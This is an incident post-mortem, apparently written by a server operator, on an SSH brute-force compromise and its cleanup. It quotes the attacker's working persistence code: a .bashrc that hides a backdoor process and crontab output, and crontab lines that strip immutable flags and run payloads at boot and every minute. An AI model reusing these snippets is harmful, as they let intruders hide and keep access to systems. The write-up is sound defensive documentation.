# Symptoms

The ssh non-interactive commands not working anymore. 
For example:
`ssh ubuntu@IP 'ls -al'`
returned empty string all the time. 
One effect of this was that all ansible playbooks executions failed.   
If I tried to ssh first on the machine and then running the command everything was fine. 

# Detection
In `.bashrc` we had only this 3 line (the old content was removed).
```
[[ $- != i ]] && [[ -z "$SSH_TTY" ]] && ! [[ "$SSH_ORIGINAL_COMMAND" =~ (^|/)scp|rsync ]] && ! [[ "$SSH_SUBSYSTEM" =~ sftp ]] && exit 0
top() { trap 'tput cnorm' INT; tput civis; { script -q -c "/usr/bin/top" /dev/null | sed -e '/>_/d' -e '/3469870/d'; } || /usr/bin/top; tput cnorm; }
crontab() { --- 2>&1 | sed 's/---/crontab/' 2>/dev/null; }
```
Removing this lines or the entire `.bashrc` recreated the file immediately.

After changing the root password and commenting the .bashrc content I found:
`sudo crontab -l`

```
@reboot /bin/sh -c "(cd '/var/tmp' && [ -f 'apt.log' ] && (chattr -i 'apt.log' 2>/dev/null; chmod +x 'apt.log' && ./'apt.log')); (cd '$HOME' && [ -f '.bash_logout' ] && (chattr -i '.bash_logout' 2>/dev/null; chmod +x '.bash_logout' && ./'.bash_logout')); "
* * * * * /bin/sh -c "(cd '/var/tmp' && [ -f 'apt.log' ] && (chattr -i 'apt.log' 2>/dev/null; chmod +x 'apt.log' && ./'apt.log')); (cd '$HOME' && [ -f '.bash_logout' ] && (chattr -i '.bash_logout' 2>/dev/null; chmod +x '.bash_logout' && ./'.bash_logout')); "
```

When I've tried to do a `ps` on the process that was hiddent in the `.bashrc` I've found:
```
root     3906174       1  0 10:11 ?        00:00:05 /tmp/sshd
```
This is a backdoor sshd that has the scope of avoiding any SSH Hardening or extra safety configs.   

# Root Cause
Since the machine was not protected with SSH Hardening, a brute-force was performed. 
The auth logs confirmed this:
`sudo ausearch -p 3906174 -i 2>/dev/null | tail -n 50`

```
Dec 13 10:23:19 agent-one-1 sshd[3925062]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=167.99.43.23  user=root
Dec 13 10:23:20 agent-one-1 sshd[3925059]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=209.38.41.181  user=root
Dec 13 10:23:22 agent-one-1 sshd[3925062]: Failed password for root from 167.99.43.23 port 55030 ssh2
Dec 13 10:23:22 agent-one-1 sshd[3925059]: Failed password for root from 209.38.41.181 port 37110 ssh2
Dec 13 10:23:24 agent-one-1 sshd[3925059]: Connection closed by authenticating user root 209.38.41.181 port 37110 [preauth]
Dec 13 10:23:51 agent-one-1 sshd[3925728]: Invalid user admin from 165.232.93.108 port 49412
Dec 13 10:23:52 agent-one-1 sshd[3925728]: pam_unix(sshd:auth): check pass; user unknown
Dec 13 10:23:52 agent-one-1 sshd[3925728]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=165.232.93.108
Dec 13 10:23:54 agent-one-1 sshd[3925728]: Failed password for invalid user admin from 165.232.93.108 port 49412 ssh2
Dec 13 10:23:56 agent-one-1 sshd[3925728]: Connection closed by invalid user admin 165.232.93.108 port 49412 [preauth]
Dec 13 10:24:06 agent-one-1 sshd[3926030]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=209.38.41.181  user=root
Dec 13 10:24:08 agent-one-1 sshd[3926030]: Failed password for root from 209.38.41.181 port 55478 ssh2
Dec 13 10:24:46 agent-one-1 sshd[3926831]: Invalid user admin from 165.232.93.108 port 56264
Dec 13 10:24:46 agent-one-1 sshd[3926831]: pam_unix(sshd:auth): check pass; user unknown
Dec 13 10:24:46 agent-one-1 sshd[3926831]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=165.232.93.108
Dec 13 10:24:48 agent-one-1 sshd[3926831]: Failed password for invalid user admin from 165.232.93.108 port 56264 ssh2
Dec 13 10:25:38 agent-one-1 sshd[3928354]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=209.38.41.181  user=root
Dec 13 10:25:40 agent-one-1 sshd[3928354]: Failed password for root from 209.38.41.181 port 50298 ssh2
```
The IPs listed here are from all over the world (Vietnam, Netherland, etc).

# Quick Action

1. Stop the machine
2. Invalidate all the secrets that were compromised (including ssh key). Most important the Google Cloud API Key was on the machine and could have been used to produced huge costs (see [Student hit with a $55,444.78 Google Cloud bill after Gemini API key leaked on GitHub](https://www.reddit.com/r/googlecloud/comments/1noctxi/student_hit_with_a_5544478_google_cloud_bill/) )

# Mitigation 

## SSH Hardening

In `/etc/ssh/sshd_config` set:

```
Port 9456 #Set here any port you want but be sure to update also the inventory.ini file
PermitRootLogin no
PasswordAuthentication no
```
And reboot the machine (or restart the sshd service).

